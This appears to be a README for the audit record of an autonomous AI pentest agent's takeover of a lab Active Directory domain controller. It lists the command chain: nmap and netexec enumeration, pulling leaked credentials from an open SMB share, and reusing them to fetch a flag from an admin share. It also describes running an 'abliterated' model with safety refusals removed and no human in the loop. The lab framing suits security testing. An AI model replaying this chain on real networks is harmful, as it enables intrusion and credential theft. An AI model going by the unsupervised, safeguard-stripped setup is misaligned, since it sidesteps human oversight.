# eng-2026-0516-ad-v32 — First Autonomous Active Directory Takeover

This directory contains the cryptographically-anchored audit record of the
first end-to-end autonomous Active Directory takeover executed by auspex.

- **Engagement ID:** `eng-2026-0516-ad-v32`
- **Date (UTC):** 2026-05-16, 15:50:38Z → 15:55:07Z (4 minutes 29 seconds wall clock)
- **Target:** Windows Server 2022 domain controller `dc.example.local` (10.20.0.10) in a closed lab range
- **Result:** Flag `HTB{ausp3x_0wn3d_ex4mple_l0cal_via_kerb3r04st_2026}` retrieved from `\\10.20.0.10\admin-share\flag.txt` as `svc_sql` (local-admin on DC)
- **Release tag:** `v0.4.29-first-autonomous-ad-takeover`
- **Tool calls:** 20 (LLM-decided, no human in the loop)

## Primary Artifacts

| File | Purpose |
| --- | --- |
| `chain.jsonl` | 160-entry HMAC-anchored audit chain (115 KB). The single source of truth for every tool call, every finding, and every admission-control decision. |
| `audit-verify.txt` | Output of the standalone verifier. Confirms chain integrity (`rows: 160 / hmac_chain: VALID / Status: VERIFIED`). |
| `THE-CHAIN.md` | Step-by-step technical walkthrough of the 8 canonical solve steps with per-step receipts drawn directly from `chain.jsonl`. |
| `mercury-narrative.md` | Federal-grade four-section engagement report (Executive Summary, Methodology w/ ATT&CK mapping, Findings Commentary, Recommendations). |

## Canonical Solve

The agent reached the flag through the following sequence. Each step is
recorded in `chain.jsonl` with its own HMAC and admission-control trace.

```text
1. nmap -sV -sC -Pn 10.20.0.10                              # DC fingerprint
2. nmap -sV -sC -Pn 10.30.0.191                             # web host fingerprint
3. nmap -sV -sC -Pn 10.30.0.128                             # file server fingerprint
4. netexec smb 10.20.0.10 --users                           # DC user enumeration
5. netexec smb 10.30.0.128 --shares                         # file server share enumeration
6. smbclient -L //10.30.0.128 -N                            # confirm 'public' share readable
7. smbclient //10.30.0.128/public -N -c 'get README.txt -'  # exfil README, parse leaked creds
8. netexec smb 10.20.0.10 -u svc_sql -p 'Summer2025!'       # auth-check -> Pwn3d! on DC
9. netexec smb 10.20.0.10 -u svc_sql -p 'Summer2025!' --shares  # enumerate admin shares
10. smbclient //10.20.0.10/admin-share -U 'svc_sql%Summer2025!' \
        -c 'get flag.txt -'                                 # FLAG
```

The full 20-call sequence (including parallel reconnaissance probes against
the web host and a Kerberoast attempt that returned no roastable accounts)
is enumerated in `THE-CHAIN.md`.

## Verifying Integrity

The audit chain is HMAC-anchored: each entry binds the SHA-256 of the
previous entry, so any tampering — re-ordering, redaction, or insertion —
breaks the chain.

```bash
auspex-audit verify chain.jsonl --key eng-2026-0516-ad-v32.hex
```

The signing key for this engagement is held in the auspex key vault. The
expected output is reproduced in `audit-verify.txt`. Any deviation from
`rows: 160 / hmac_chain: VALID / Status: VERIFIED` indicates tampering.

## Architectural Properties Demonstrated

- **Open-weights LLM** — Abliterated Gemma 4 31B Dense (Apache 2.0, in-house
  abliteration), served on customer-owned hardware. No frontier-lab API in
  the runtime path.
- **D-CIPHER planner/executor split** with state-passing across steps.
- **Signed-policy gate** (ed25519, 13-check admission pipeline). 42
  `check_result` entries in this chain show every tool call cleared policy.
- **HMAC-anchored, tamper-evident audit chain** — the present file.
- **4-layer anti-hallucination stack** (target-grounding, value-grounding,
  fabricated-hash refusal, refusal-feedback to planner).
- **Strategist with LIST-THEN-READ forcing function**, visible at steps 6→7
  of the canonical solve where the agent enumerated share contents before
  attempting credentialed access.
- **LoRA v19** trained on a permissively-licensed corpus (Apache/MIT only).

## Provenance

- First entry HMAC: `1a8fb52cf3ee79de35844f2fbd08666ece5fc6eb2c04a27815c240bdc5244fd9`
- Last entry HMAC: `62b57ba011bc44312f9782979954bf6eabbc4ce23c01007513ce2ad81f39bd18`
- Flag-capture HMAC (sequence 150): `348191611e10680c…`
- Tag: `v0.4.29-first-autonomous-ad-takeover`
